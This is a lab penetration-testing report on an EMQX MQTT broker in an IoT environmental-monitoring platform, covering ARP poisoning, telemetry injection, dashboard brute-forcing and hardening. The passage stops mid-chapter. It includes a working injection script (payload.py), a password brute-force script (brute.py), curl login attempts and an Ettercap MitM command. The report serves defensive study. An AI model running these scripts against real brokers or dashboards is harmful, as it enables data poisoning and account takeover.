# Security Assessment of MQTT Broker and IoT Communication Infrastructure: Attack Simulation, Vulnerability Analysis, and Security Hardening Using EMQX and EnviroMesh

**Academic & Technical Cybersecurity Research Report**  
**Author:** EnviroMesh Security Engineering & Research Group  
**Target Infrastructure:** EnviroMesh Dual-Tier IoT Telemetry Processing Platform  
**Target Software Stack:** EMQX v5.8.8 Community Edition, Eclipse Paho MQTT, TimescaleDB, FastAPI, Docker Engine  
**Laboratory Testbed:** Kali Linux 2026.x, Ettercap 0.8.3.1, Wireshark 4.x, Python 3.11/3.14  
**Date:** November 2026  
**Classification:** Controlled Laboratory Security Evaluation (Academic / Defense-in-Depth)

---

## Executive Summary

Internet of Things (IoT) ecosystems rely heavily on lightweight messaging protocols to transport telemetry across distributed networks. Among these protocols, the Message Queuing Telemetry Transport (MQTT) standard is the de facto industry choice due to its low protocol overhead, publish/subscribe decoupled architecture, and flexible Quality of Service (QoS) guarantees. However, when deployed with default configurations, unauthenticated listeners, permissive topic access control lists (ACLs), or over plaintext transport (TCP port 1883), MQTT brokers introduce catastrophic attack surfaces into industrial and environmental monitoring infrastructures.

This report presents an empirical, end-to-end security assessment conducted against the **EnviroMesh** environmental telemetry platform. EnviroMesh employs a hierarchical edge-to-core architecture comprising ESP32 sensor nodes, edge gateways (Raspberry Pi 1) running local SQLite write-ahead logging (WAL) buffers, an EMQX message broker cluster, and a centralized Core processing server (Raspberry Pi 2) with FastAPI and TimescaleDB.

Through structured penetration testing in a controlled laboratory environment, we simulated real-world attack scenarios executed from an adversarial workstation (Kali Linux):
1. **Layer 2 Man-in-the-Middle (MitM) & Traffic Eavesdropping:** Address Resolution Protocol (ARP) cache poisoning using Ettercap and packet dissection with Wireshark to intercept and decode plaintext MQTT telemetry envelopes in real time.
2. **Unauthorized Message Injection & Topic Discovery:** Exploiting unauthenticated broker configurations and wildcard subscription filters (`enviromesh/gateway/+/telemetry`) to impersonate legitimate gateways and inject rogue telemetry.
3. **Application Validation Bypass & Data Poisoning:** Assessing input sanitization boundaries in the backend pipeline; evaluating how physical boundary checks reject anomalous values (150°C) while plausibly bounded false telemetry (40°C) successfully poisons the historical time-series database.
4. **Administrative Interface Exploitation:** Automated online credential guessing against the EMQX HTTP Management Dashboard REST API (`/api/v5/login`) to identify weak custom administrative credentials.
5. **Defense-in-Depth Remediation & Hardening:** Implementation of password-based client authentication, strict per-client publish/subscribe Access Control Lists (ACLs), TLS cryptographic transport encryption, broker-level connection concurrency caps, client keep-alive tuning, and host firewall rate limiting via Linux `iptables`.

The assessment confirms that while application-level numerical validation provides a baseline filter against physical sensor anomalies, it cannot compensate for weak transport security or the lack of cryptographic device identity. Security in distributed IoT networks must be enforced systematically across Layer 2 isolation, Layer 4/7 transport encryption (TLS 1.3), broker-level identity authentication, granular topic ACLs, and host kernel connection filtering.

---

## Chapter 1: Introduction and Experimental Architecture

### 1.1 Context and Problem Statement

The rapid proliferation of industrial and environmental monitoring IoT solutions has outpaced the adoption of rigorous security engineering practices. Constrained edge microcontrollers (e.g., ESP32, STM32) and embedded Linux gateways (e.g., Raspberry Pi) frequently operate in physically accessible, untrusted, or semi-trusted local area networks (LANs). When telemetry transport relies on unencrypted MQTT sessions over TCP port 1883, the confidentiality, integrity, and authenticity of the entire data pipeline are severely compromised.

In environmental monitoring networks such as EnviroMesh—designed to monitor hazardous gases ($MQ-2$), ambient temperature/humidity ($DHT22$), atmospheric pressure ($BMP280$), and water leaks—data integrity is critical. False negatives (suppressed alarms during gas leakage or fire) can cause catastrophic physical damage, while false positives (injected panic thresholds) trigger unwarranted facility evacuations and operational downtime.

### 1.2 Assessment Objectives

The primary objectives of this laboratory assessment are:
1. **Analyze Vulnerabilities in Plaintext MQTT:** Quantify the exposure of sensor payloads to passive and active eavesdropping on local network segments.
2. **Demonstrate Telemetry Injection & Spoofing:** Evaluate whether an unauthorized party can publish fabricated sensor metrics by spoofing device and gateway identifiers.
3. **Examine Boundary Validation Limitations:** Determine the efficacy and failure modes of application-level range validation routines when processing malicious payloads.
4. **Assess Administrative Interface Resilience:** Evaluate the exposure and brute-force resistance of the broker web dashboard.
5. **Formulate and Verify Hardening Countermeasures:** Implement broker-level authentication, authorization, TLS encryption, and network rate limiting, empirically re-testing the controls to establish residual risk.

### 1.3 Scope and Limitations

* **Included in Scope:**
  * EMQX Broker v5.8.8 Community Edition configuration and runtime listeners.
  * MQTT communication between edge gateways and the central Core processing backend.
  * Application-level schema and range validation services (`telemetry_validator.py`, `database_writer.py`).
  * Administrative web console authentication (`:18083/api/v5/login`).
  * Linux kernel packet filtering and connection tracking via `iptables`.
* **Out of Scope:**
  * Physical side-channel attacks against microcontrollers (e.g., power analysis, JTAG fault injection).
  * Direct exploitation of the underlying Linux kernel memory or hypervisor escape.
  * Denial-of-Service volumetric floods that overwhelm physical network switches.

### 1.4 Laboratory Environment & Hardware/Software Specifications

The assessment was executed within an isolated laboratory virtualization network simulating the multi-tier EnviroMesh topology. The system roles and software versions deployed during the assessment are detailed in Table 1.1.

| Node Name              | Role in Assessment             | Operating System / Environment     | IP Address (Lab Session) | Software & Version                             |
| :--------------------- | :----------------------------- | :--------------------------------- | :----------------------- | :--------------------------------------------- |
| **Kali Workstation**   | Adversary / Penetration Tester | Kali Linux 2026.x (Debian-based)   | `192.168.236.40`         | Ettercap v0.8.3.1, Wireshark v4.x, Python 3.11 |
| **EnviroMesh Gateway** | Field Aggregator / Forwarder   | Raspberry Pi OS / Debian Container | `192.168.236.180`        | Python 3.14, Paho-MQTT v2.1.0, SQLite 3 WAL    |
| **EnviroMesh Core**    | Broker Server & Database Host  | Ubuntu / Debian Docker Host        | `192.168.236.194`        | EMQX v5.8.8-ce, TimescaleDB, FastAPI 0.110.1   |

> [!NOTE]
> In production architecture plans, the nodes are assigned static IP addresses on the `192.168.1.0/24` management subnet (`.5` Core, `.20` Gateway 1, `.30` Gateway 2). During this laboratory testing session, the virtualization hypervisor dynamically mapped the nodes into the dedicated isolated laboratory segment `192.168.236.0/24`. All physical and logical mechanisms remain identical.

### 1.5 System Architecture and Data Flow

The EnviroMesh platform uses a two-tier hierarchy:
1. **Edge Tier:** Sensor nodes communicate sensor readings to local gateways via LoRa (SX1278 SPI, 433 MHz) or local Wi-Fi MQTT. Edge gateways validate payloads, wrap them into a normalized JSON schema, write them to a local SQLite database in Write-Ahead Logging (WAL) mode for offline durability, and forward batches over MQTT to the central Core broker.
2. **Core Tier:** The central EMQX broker ingests incoming gateway traffic and routes it to backend worker services (`mqtt_subscriber`). The subscriber invokes `telemetry_validator.py` to enforce numerical plausibility, performs duplicate message suppression via `processed_messages`, and writes validated readings to TimescaleDB.

```mermaid
flowchart TD
    subgraph FieldTier["Field & Sensor Layer"]
        ESP_LoRa["LoRa Node (G11/G41)<br/>SX1278 SPI Transceiver"]
        ESP_WiFi["Wi-Fi Node (G31/G51)<br/>Plaintext MQTT 1883"]
    end

    subgraph EdgeTier["Edge Gateway Layer (192.168.236.180)"]
        GW_Ingest["Local EMQX & Ingestion Worker"]
        GW_Queue[("SQLite Queue (WAL Mode)<br/>Offline Buffering")]
        GW_Forward["MQTT Forwarder Service<br/>(Paho-MQTT 2.1.0)"]
        GW_Ingest --> GW_Queue --> GW_Forward
    end

    subgraph AttackerWorkstation["Adversarial Station (192.168.236.40)"]
        Kali_ARP["Ettercap 0.8.3.1<br/>ARP Poisoning"]
        Kali_Sniff["Wireshark 4.x<br/>Packet Dissection"]
        Kali_Inject["Python Attack Scripts<br/>Payload / Brute-Force"]
    end

    subgraph CoreTier["Core Processing Server (192.168.236.194)"]
        Core_EMQX["Central EMQX Broker v5.8.8-ce<br/>Port 1883 (TCP) / 8883 (TLS)<br/>Dashboard 18083"]
        Core_Sub["FastAPI Backend Subscriber<br/>(mqtt_subscriber.py)"]
        Core_Val{"Telemetry Validator<br/>(telemetry_validator.py)"}
        Core_DB[("TimescaleDB / PostgreSQL<br/>sensor_telemetry")]
        
        Core_EMQX --> Core_Sub --> Core_Val
        Core_Val -- "Valid" --> Core_DB
        Core_Val -- "Out-of-Range" --> Discard["Discard Payload & Log Warning"]
    end

    ESP_LoRa -->|"433 MHz RF"| GW_Ingest
    ESP_WiFi -->|"TCP 1883"| GW_Ingest
    GW_Forward ==>|"TCP 1883 / TLS 8883"| Core_EMQX

    Kali_ARP -.->|"ARP Poisoning (MitM)"| GW_Forward
    Kali_ARP -.->|"ARP Poisoning (MitM)"| Core_EMQX
    Kali_Sniff -.->|"Eavesdrop Plaintext"| GW_Forward
    Kali_Inject -.->|"Unauthorized Injection"| Core_EMQX
```

---

## Chapter 2: Initial EMQX Configuration and Vulnerable Environment

### 2.1 Containerized EMQX Deployment

The central message broker was deployed within a containerized Docker environment. In the baseline vulnerable configuration, EMQX was deployed using the official Docker image with command-line environment overrides:

```bash
docker run -d --name emqx \
  -p 1883:1883 -p 18083:18083 \
  -e EMQX_ALLOW_ANONYMOUS=false \
  emqx/emqx:latest
```

This deployment exposed two primary network listening ports to the host network interface:
* **TCP Port 1883:** Standard unencrypted MQTT listener (`listeners.tcp.default`).
* **TCP Port 18083:** HTTP management console for the EMQX Dashboard and REST API (`dashboard.listeners.http`).

![Figure 2.1 – Initial EMQX configuration viewed in GNU nano displaying listener bindings and authentication configuration.](./screenshots/emqx-config-listeners.png)

*Figure 2.1 – Initial EMQX configuration file (`emqx.conf`) viewed in GNU nano, illustrating TCP listener on `0.0.0.0:1883`, dashboard on `0.0.0.0:18083`, and initial authentication block.*

### 2.2 Exact EMQX Version Identification

While the initial run command utilized the transient `:latest` container tag, capturing the HTTP response headers and JSON responses from the management API during exploitation revealed the exact broker release:

```json
{
  "version": "5.8.8",
  "license": {
    "edition": "ce"
  }
}
```

The running software is verified as **EMQX Version 5.8.8 Community Edition (`ce`)**. Identifying the exact build is vital for reproducible vulnerability research, as authentication backends, ACL rule syntaxes (HOCON format), and REST API endpoints changed significantly between EMQX 4.x and EMQX 5.x.

### 2.3 Built-in Authentication Database and Anonymous Access Trap

A critical vulnerability in the baseline configuration stemmed from the operational state of the EMQX authentication backend. In EMQX 5.x, client authentication is handled through an extensible authentication chain. Setting `-e EMQX_ALLOW_ANONYMOUS=false` alone does not automatically secure the broker if no functional authentication backend is active.

In the initial deployment, the administrator configured a password-based authentication mechanism using the built-in database (Mnesia / RocksDB backend). However, as shown in laboratory captures, this backend was toggled off during testing:

![Figure 2.2 – EMQX Web Console displaying the Built-in Database Password-Based authentication mechanism in Connected and Enabled state.](./screenshots/built-in-database.png)
*Figure 2.2 – EMQX Dashboard Access Control panel showing "Built-in Database Password-Based" authentication enabled.*

![Figure 2.3 – EMQX Web Console displaying the Built-in Database Password-Based authentication mechanism toggled to the Disabled state.](./screenshots/built-in-database-off.png)
*Figure 2.3 – EMQX Dashboard showing the Built-in Database authentication backend disabled (toggle switch greyed out).*

When the primary authentication mechanism is disabled and no secondary authenticator is configured, the broker falls back to its default unauthenticated state or allows connections that do not match configured credential sets. Furthermore, this built-in database must be strictly distinguished from the **external application database**:
* **EMQX Built-in Database (Internal Mnesia/KV):** Internal to the Erlang VM running EMQX; stores MQTT client credentials, client IDs, and runtime ACL rules.
* **EnviroMesh Application Database (TimescaleDB / PostgreSQL):** External relational time-series database running on the Core server; stores environmental sensor readings, physical metadata, and administrative web user credentials.

Disabling the internal authentication mechanism left the broker listeners accessible to any client on the network without valid cryptographic tokens or passwords.

---

## Chapter 3: ARP Spoofing and MQTT Traffic Interception

### 3.1 Fundamentals of ARP and Man-in-the-Middle (MitM) Attacks

The Address Resolution Protocol (ARP, RFC 826) operates at the Data Link Layer (OSI Layer 2) to dynamically map 32-bit IPv4 addresses to 48-bit Ethernet Media Access Control (MAC) addresses. Because ARP was designed without cryptographic authentication, operating systems automatically update their local ARP cache tables upon receiving ARP reply packets, regardless of whether a corresponding request was transmitted (gratuitous ARP).

In a switched Ethernet or bridge-isolated network, unicast frames are forwarded strictly to the switch port associated with the destination MAC address. An attacker on the same broadcast domain can subvert this behavior by continuously transmitting forged ARP reply messages:
* Informing the Gateway (`192.168.236.180`) that the Core Broker (`192.168.236.194`) resides at the Attacker's MAC address (`08:00:27:1f:b7:23`).
* Informing the Core Broker (`192.168.236.194`) that the Gateway (`192.168.236.180`) resides at the Attacker's MAC address (`08:00:27:1f:b7:23`).

When combined with kernel-level IPv4 packet forwarding (`net.ipv4.ip_forward=1`), the attacker becomes an invisible Man-in-the-Middle (MitM) proxy, intercepting and forwarding all Layer 3 traffic between the gateway and broker without breaking connectivity.

### 3.2 Execution of the Interception Attack

The attack was conducted from the Kali Linux terminal using `ettercap` in text mode (`-T`) targeting the two victim endpoints over network interface `eth0`:

![Figure 3.1 – Kali Linux terminal session establishing ARP poisoning against the Gateway and EMQX Broker using Ettercap.](./screenshots/steps-arp-poisonning.png)

*Figure 3.1 – Terminal execution of network configuration checks (`ip a`), kernel packet forwarding activation (`sysctl net.ipv4.ip_forward=1`), and Ettercap ARP remote poisoning execution (`ettercap -T -M arp:remote /192.168.236.180// /192.168.236.194// -i eth0`).*

Ettercap successfully poisoned the ARP caches of both targets, routing all bidirectional traffic through Kali's interface `eth0` (`08:00:27:1f:b7:23`).

### 3.3 Packet Dissection and Plaintext Exposure

With traffic diverted through the attacker's network stack, packet capture tools immediately revealed the full contents of the MQTT session:

![Figure 3.2 – Wireshark packet capture inspecting intercepted MQTT traffic on TCP port 1883.](./screenshots/arp-poison-result-with-wireshark.png)
*Figure 3.2 – Wireshark dissection of Frame 1660 showing Ethernet II frame directed to Kali's MAC (`08:00:27:1f:b7:23`), encapsulating TCP segment to port 1883 with plaintext JSON MQTT payload.*

Inspection of Frame 1660 in Wireshark provides undeniable empirical proof of Layer 2 diversion and lack of transport encryption:
* **Ethernet II Layer:** Source MAC is Intel NIC `b4:6b:fc:bb:f0:ee` (Gateway), but Destination MAC is VirtualBox/PCS `08:00:27:1f:b7:23` (Kali Workstation), confirming successful ARP interception.
* **IP Layer:** Source IP `192.168.236.180`, Destination IP `192.168.236.194`.
* **Transport Layer:** Transmission Control Protocol, Source Port `51587`, Destination Port `1883`.
* **Application Layer (MQTT):** Protocol name `MQIsdp` / `MQTT`, Message Type `Publish Message`, Topic `enviromesh/gateway/GW02/telemetry`.
* **Payload:** Fully legible UTF-8 JSON text containing message IDs, timestamps, device IDs (`G11`), and raw metric readings.

![Figure 3.3 – Ettercap live stream dissection displaying intercepted MQTT telemetry JSON in real time.](./screenshots/apr-poison-result-with-ettercap-and-shows-json-value-in-details.png)
*Figure 3.3 – Real-time Ettercap packet stream output capturing plaintext JSON telemetry payloads routed from Gateway `192.168.236.180:51241` to Core `192.168.236.194:1883`.*

```json
{
  "message_id": "1091ac2d-39ca-4757-871d-f66dd157ed75",
  "timestamp": "2026-11-15T13:32:52.843173+00:00",
  "device_id": "G11",
  "group_code": "G1",
  "zone": "Sector_A_Warehouse",
  "protocol": "lora",
  "gateway_id": "GW02",
  "gateway_received_at": "2026-11-15T13:32:52.952369+00:00",
  "ingress_topic": "enviromesh/devices/G11/telemetry",
  "metrics": {
    "gas_ppm": 53.1,
    "smoke_detected": false,
    "temperature_c": 24.6,
    "humidity": 55.2,
    "water_leak": 0
  },
  "device_metadata": {
    "firmware_version": "1.0.0",
    "simulated": true,
    "anomaly_mode": "none"
  }
}
```

### 3.4 Technical Distinction: Network Spoofing vs. Application Compromise

It is vital to distinguish between what ARP spoofing achieves and what it does not:
1. **Confidentiality Failure (CWE-319: Cleartext Transmission of Sensitive Information):** Because MQTT on port 1883 uses cleartext TCP, any device on the switched segment capable of performing ARP spoofing or port mirroring can read every sensor metric, system timestamp, and device identifier.
2. **ARP Poisoning Does Not Break Authentication:** ARP poisoning operates at Layer 2. It redirects packet routing; it does not generate valid application credentials. If the MQTT broker had enforced mutual TLS (mTLS) or robust password-based authentication, the attacker could inspect ciphertext or handshake exchanges, but could not inject forged packets into the authenticated stream without invalidating the cryptographic signatures or TCP sequence numbers.
3. **The Root Cause:** The root vulnerability enabling packet readability is the absence of TLS encryption on port 1883.

---

## Chapter 4: MQTT Telemetry Injection and Topic Misconfiguration

### 4.1 Exploiting Unauthenticated Access with `payload.py`

Armed with knowledge of the topic structure and JSON envelope schema obtained through network sniffing, the attacker constructed an autonomous injection script in Python using the `paho-mqtt` library.

The script (`payload.py`) established a connection to the Core EMQX broker on port 1883 without providing credentials:

```python
import paho.mqtt.client as mqtt
import time
import json

MQTT_BROKER_IP = "192.168.236.194"
TOPIC = "enviromesh/gateway/GW02/telemetry"

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION1)
client.connect(MQTT_BROKER_IP, 1883)
client.loop_start()

while True:
    PAYLOAD = json.dumps({
        "message_id": "HACKED-BY-KALI",
        "device_id": "G11",
        "gateway_id": "GW02",
        "timestamp": "1999-01-01T00:00:00.000000+00:00",
        "metrics": {
            "temperature_c": 150.0,
            "gas_ppm": 9999.9,
            "smoke_detected": True
        }
    })

    client.publish(TOPIC, PAYLOAD)
    print(f"Envoyé: {PAYLOAD}")
    time.sleep(1)
```

![Figure 4.1 – Execution of payload.py on Kali Linux continuously publishing forged telemetry packets to the broker.](./screenshots/sending-fake-data-telemetry.png)
*Figure 4.1 – Terminal execution of `payload.py` showing successful MQTT publication of forged packets containing `message_id: "HACKED-BY-KALI"`.*

### 4.2 Topic Namespace Fuzzing and Wildcard Analysis

To map the broker's topic authorization boundaries, the attacker performed topic discovery by systematically publishing to variations of the gateway topic hierarchy:

```text
Test 1: TOPIC = "enviromesh/gateway/GW02/telemetry"       --> [ACCEPTED / INGESTED]
Test 2: TOPIC = "enviromesh/gateway/GW02/telemetryeee"    --> [ACCEPTED by Broker / IGNORED by Backend]
Test 3: TOPIC = "enviromesh/gateway/GW03/telemetry"       --> [ACCEPTED / INGESTED]
Test 4: TOPIC = "enviromesh/gateways/GW02/telemetry"      --> [ACCEPTED by Broker / IGNORED by Backend]
Test 5: TOPIC = "enviromeshe/gateway/GW02/telemetry"      --> [ACCEPTED by Broker / IGNORED by Backend]
```

#### MQTT Wildcard Semantics Explained:
* **Single-Level Wildcard (`+`):** Matches exactly one topic level between delimiters. For example, `enviromesh/gateway/+/telemetry` matches `enviromesh/gateway/GW01/telemetry` and `enviromesh/gateway/GW02/telemetry`, but does not match `enviromesh/gateway/GW01/subzone/telemetry`.
* **Multi-Level Wildcard (`#`):** Matches any number of trailing topic levels. For example, `enviromesh/#` matches any topic beginning with `enviromesh/`.

#### The Architectural Misconfiguration:
In `raspberry_pi/core/backend/services/mqtt_subscriber.py`, the backend service subscribes using the single-level wildcard:
```python
TOPIC_PREFIX = os.getenv("MQTT_TOPIC", "enviromesh/gateway/+/telemetry")
```
Crucially, **a wildcard subscription in an ingestion service is standard and legitimate architectural practice**—it allows a centralized backend to aggregate telemetry from dozens of gateways without maintaining hardcoded subscriptions for each gateway ID.

The severe security vulnerability was **not** the backend's subscription filter, but the **complete absence of broker-side publish Access Control Lists (ACLs)**. Because EMQX was operating with anonymous access permitted and default allow rules, any connected client was permitted to publish to any topic string. An attacker could publish to `enviromesh/gateway/GW02/telemetry`, `enviromesh/gateway/GW03/telemetry`, or arbitrary non-existent gateway topics (such as `GW05`), and the backend subscriber processed them indiscriminately.

---

## Chapter 5: Fake Telemetry Injection and Application-Level Validation

### 5.1 Experiment 1: Out-of-Range Telemetry Injection

In the initial injection attempt, the attacker set physical metrics designed to represent an extreme emergency condition:
* `temperature_c`: `150.0` °C
* `gas_ppm`: `9999.9` ppm
* `smoke_detected`: `True`
* `timestamp`: `"1999-01-01T00:00:00.000000+00:00"`
* `message_id`: `"HACKED-BY-KALI"`

When published to `enviromesh/gateway/GW02/telemetry`, the message passed through the EMQX broker without impediment. The broker, acting strictly as a message router, does not inspect or validate JSON payload internals.

![Figure 5.1 – Backend logs capturing reception of the injected telemetry from device G11.](./screenshots/show-result-from-logs-of-mqtt-server-of-attack.png)
*Figure 5.1 – Backend service logs showing the reception of MQTT packets routed through the broker from unauthorized client.*

However, as the payload reached the Core backend ingestion service, it encountered the application validation filter defined in `raspberry_pi/core/backend/services/telemetry_validator.py`:

```python
METRIC_RANGES = {
    "gas_ppm": (0, 10000),
    "gas_adc_raw": (0, 4095),
    "water_adc_raw": (0, 4095),
    "temperature_c": (-40, 85),
    "humidity": (0, 100),
    "pressure_hpa": (300, 1100),
    "water_leak": (0, 1),
    "motion_detected": (0, 1),
}
```

Because `150.0` exceeds the maximum physical operational threshold of the sensor hardware ($85$ °C), the validator rejected the packet:

![Figure 5.2 – Core backend logs recording the rejection of the 150°C reading by telemetry_validator.py.](./screenshots/telemetryfailed-temp-out-of-range.png)
*Figure 5.2 – Log capture demonstrating input sanitization: `[WARNING] telemetry_validator: Metric temperature_c out of range: 150.0 (expected -40-85)` followed by packet discard.*

### 5.2 Experiment 2: In-Range False Telemetry Injection (Database Poisoning)

Recognizing that the application enforced strict physical bounds checking, the attacker modified `payload.py` to inject plausible environmental metrics:
* `temperature_c`: `45.0` °C (well within the $-40$ to $85$ °C range)
* `gas_ppm`: `45.9` ppm (within $0$ to $10,000$ ppm)
* `smoke_detected`: `True`
* `gateway_id`: `"GW05"` (spoofed gateway ID)
* `device_id`: `"G11"`
* `message_id`: `"HACKED-BY-KALI"`
* `timestamp`: `"1999-01-01T00:00:00.000000+00:00"`

![Figure 5.3 – Core backend logs showing reception of forged telemetry published under fake gateway identity GW05.](./screenshots/attacker-publish-from-fake-gateways.png)
*Figure 5.3 – Terminal execution of `dockelogs enviromesh-backend` showing successful ingestion of telemetry for device G11 arriving under fake gateway topic `enviromesh/gateway/GW05/telemetry`.*

Because all metrics conformed to `METRIC_RANGES`, `telemetry_validator.py` returned `True`. The payload was forwarded directly to `database_writer.py`, which executed an `INSERT` statement into the TimescaleDB hypertable `sensor_telemetry`.

Verification was conducted by querying the PostgreSQL/TimescaleDB container instance directly via `psql`:

![Figure 5.4 – PostgreSQL psql console querying TimescaleDB confirming insertion of the forged telemetry record.](./screenshots/attackers-data-in-bdd.png)
*Figure 5.4 – SQL query execution in `psql` showing the injected record with `message_id = 'HACKED-BY-KALI'` successfully stored in `sensor_telemetry`.*

```text
enviromesh=# SELECT timestamp, device_id, gateway_id, protocol, message_id, metrics, metadata
enviromesh-# FROM sensor_telemetry
enviromesh-# WHERE message_id = 'HACKED-BY-KALI';

timestamp              | device_id | gateway_id | protocol | message_id     | metrics                                                        | metadata
-----------------------+-----------+------------+----------+----------------+----------------------------------------------------------------+----------
1999-01-01 00:00:00+00 | G11       | GW02       |          | HACKED-BY-KALI | {"gas_ppm": 45.9, "temperature_c": 45.0, "smoke_detected": true} | {}
(1 row)
```

### 5.3 Analysis of Failure Modes: Range Validation vs. Cryptographic Authenticity

This experiment demonstrates a fundamental principle of IoT cybersecurity: **Input range validation enforces physical plausibility, not data authenticity.**

| Property                | Application Validator (`telemetry_validator.py`)                                                               | Cryptographic Identity & Transport Security                                                    |
| :---------------------- | :------------------------------------------------------------------------------------------------------------- | :--------------------------------------------------------------------------------------------- |
| **Defends Against**     | Broken hardware sensors, ADC bit errors, electrical spikes                                                     | Rogue clients, unauthorized injection, MitM tampering, spoofing                                |
| **Verification Method** | Evaluates if $X_{min} \le value \le X_{max}$                                                                   | Validates digital signature, TLS certificate, or HMAC token                                    |
| **Vulnerability**       | Completely blind to forged values within valid physical bounds                                                 | Rejects any payload from unauthenticated or unauthorized keys                                  |
| **Time-Series Impact**  | Allows arbitrary historical timestamps (`1999-01-01`), corrupting time-series analytics and retention policies | Prevents injection of invalid timestamps when coupled with server-side monotonic sanity checks |

Because `database_writer.py` relied on `telemetry.get("timestamp") or now`, an attacker could backdate or future-date records, skewing aggregate window calculations (`time_bucket`) in TimescaleDB and corrupting downstream dashboards and automated alerting logic.

---

## Chapter 6: EMQX Dashboard Authentication Attack

### 6.1 The Role and Architecture of the EMQX Dashboard

The EMQX Management Dashboard is a web application and REST API operating on port 18083 (`/api/v5`). It provides cluster telemetry, active client connection tables, topic subscription inspection, listener configuration, authentication database management, and rule engine execution.

EMQX Role-Based Access Control (RBAC) defines two built-in administrative roles:
1. **Administrator:** Complete read/write privileges across all cluster nodes, including the ability to terminate active client connections, modify ACL rules, create new users, inspect cached messages, and restart broker services.
2. **Viewer:** Read-only visibility into operational metrics, connection counts, and topic statistics.

If an attacker gains administrative dashboard privileges, they possess total control over the messaging fabric, enabling complete denial-of-service, data exfiltration, or silent reconfiguration of security policies.

### 6.2 Default Credential Risk vs. Weak Password Selection

In standard documentation, EMQX specifies default administrative credentials:
* **Username:** `admin`
* **Default Password:** `public`

Administrators are urged to modify this password during deployment or supply an override via the environment variable `EMQX_DASHBOARD__DEFAULT_PASSWORD`.

In our laboratory deployment, the default password `public` had been replaced. However, rather than generating an entropy-rich passphrase, the administrator configured a weak dictionary password: `admin123`.

### 6.3 Automated Brute-Force Password Guessing Attack

To demonstrate the risk of exposing port 18083 without transport protection, account lockout policies, or rate limiting, the attacker developed an automated dictionary brute-force script in Python:

![Figure 6.1 – GNU nano editor displaying the Python brute-force script targeting the EMQX login API.](./screenshots/python-brute-force-script.png)
*Figure 6.1 – Source code of `brute.py` demonstrating iterative POST requests to `http://192.168.236.194:18083/api/v5/login` reading credentials from `pass.txt`.*

```python
import requests
import sys

url = "http://192.168.236.194:18083/api/v5/login"
headers = {"Content-Type": "application/json"}

with open("pass.txt", "r") as f:
    passwords = f.read().splitlines()

for pwd in passwords:
    data = {"username": "admin", "password": pwd}
    response = requests.post(url, json=data, headers=headers)
    if "BAD_USERNAME_OR_PWD" not in response.text:
        print(f"[+] SUCCESS: {pwd}")
        break
    else:
        print(f"[-] Failed: {pwd}")
```

The script was verified against raw `curl` commands to confirm API response formats:

![Figure 6.2 – Manual curl commands testing invalid credentials versus the valid password admin123.](./screenshots/curl-brute-force.png)
*Figure 6.2 – Terminal capture comparing failed authentication response (`BAD_USERNAME_OR_PWD`) against successful authentication returning JWT bearer token and EMQX version 5.8.8.*

* **Failed Attempt:**
  ```bash
  curl -X POST http://192.168.236.194:18083/api/v5/login \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"pocox3"}'
  # Response: {"code":"BAD_USERNAME_OR_PWD","message":"Auth failed"}
  ```
* **Successful Attempt:**
  ```bash
  curl -X POST http://192.168.236.194:18083/api/v5/login \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"admin123"}'
  # Response: {"version":"5.8.8","token":"eyJhbGciOi...","license":{"edition":"ce"}}
  ```

Executing `python3 brute.py` completed in under two seconds:

![Figure 6.3 – Terminal execution of brute.py displaying password recovery success.](./screenshots/brute-force-result.png)

*Figure 6.3 – Output of `brute.py` showing rejected candidates (`mouhadjer`, `pocox3`) and immediate discovery of `admin123`.*

### 6.4 Key Finding: Custom Weak Credentials vs. Default Credentials

The empirical evidence disproves any claim that the system was vulnerable to default credentials. The administrator *had* modified the default password (`public`). However, substituting a default password with a trivial dictionary variation (`admin123`) provided zero practical security against automated attack scripts.

Furthermore, the EMQX 5.8.8 REST API did not enforce account lockout, exponential backoff, or IP-based connection throttling out of the box, allowing hundreds of login attempts per second without triggering alert thresholds.

---

## Chapter 7: Security Hardening and Defensive Configuration

Following the exploitation phase, comprehensive defensive hardening was engineered across the broker configuration, network listeners, and host firewall.

### 7.1 Secure Broker Configuration and Client Authentication

To remediate unauthorized message injection and client impersonation, anonymous access was disabled and the built-in authentication backend was properly bootstrapped and locked down.

In `raspberry_pi/core/docker-compose.yml` and `.env`, client credentials and TLS transport flags were formalized:

![Figure 7.1 – Environment configuration file defining strong credentials and enabling TLS transport.](./screenshots/mqtt-config-secure.png)

*Figure 7.1 – Environment variables configuring forwarding credentials (`gw_forwarder`, `gw02_forwarder`) and activating `MQTT_CORE_USE_TLS=true`.*

```ini
# Forwarding target (emqx-core service in Docker network)
MQTT_CORE_HOST=emqx-core
MQTT_CORE_PORT=1883
MQTT_CORE_USE_TLS=true
MQTT_CORE_USERNAME=gw_forwarder
MQTT_CORE_PASSWORD=gw_forward_secret
MQTT_CORE_2_USERNAME=gw02_forwarder
MQTT_CORE_2_PASSWORD=gw02_forward_secret
```

Inside `raspberry_pi/core/emqx/emqx.conf`, password-based authentication was anchored to a pre-hashed bcrypt user database (`users.json`):

```hocon
authentication = [
  {
    mechanism = password_based
    backend = built_in_database
    bootstrap_file = "/opt/emqx/etc/users.json"
    bootstrap_type = plain
    password_hash_algorithm {
      name = bcrypt
    }
  }
]
```

### 7.2 Principle of Least Privilege: Granular Topic ACLs

To prevent gateway impersonation and isolate topic access, strict Access Control Lists (ACLs) were deployed via `/opt/emqx/etc/acl.conf`.

![Figure 7.2 – Nano editor displaying strict least-privilege rules configured in acl.conf.](./screenshots/acl-config.png)

*Figure 7.2 – Configuration of `acl.conf` establishing explicit publish boundaries for `gw01_forwarder` and `gw02_forwarder`, read access for backend, and default deny.*

```erlang
%% EnviroMesh Core - Central EMQX ACL (RPi 2)
%% EMQX 5.x file-based authorisation.
%% Mount at: /opt/emqx/etc/acl.conf

%% Gateway forwarders: Strictly scoped to their own gateway ID
{allow, {username, "gw01_forwarder"}, publish, [
  "enviromesh/gateway/GW01/telemetry",
  "enviromesh/gateway/GW01/status"
]}.

{allow, {username, "gw02_forwarder"}, publish, [
  "enviromesh/gateway/GW02/telemetry",
  "enviromesh/gateway/GW02/status"
]}.

%% Backend subscriber: Permitted to read all gateway telemetry
{allow, {username, "enviromesh_backend"}, subscribe, [
  "enviromesh/gateway/+/telemetry",
  "enviromesh/gateway/+/status"
]}.

%% Administrative & Monitoring Accounts
{allow, {username, "admin"}, all, ["#"]}.
{allow, {username, "monitor"}, subscribe, ["#"]}.

%% Catch-All Rule: Deny everything else
{deny, all, all, ["#"]}.
```

#### Security Impact of the ACL Architecture:
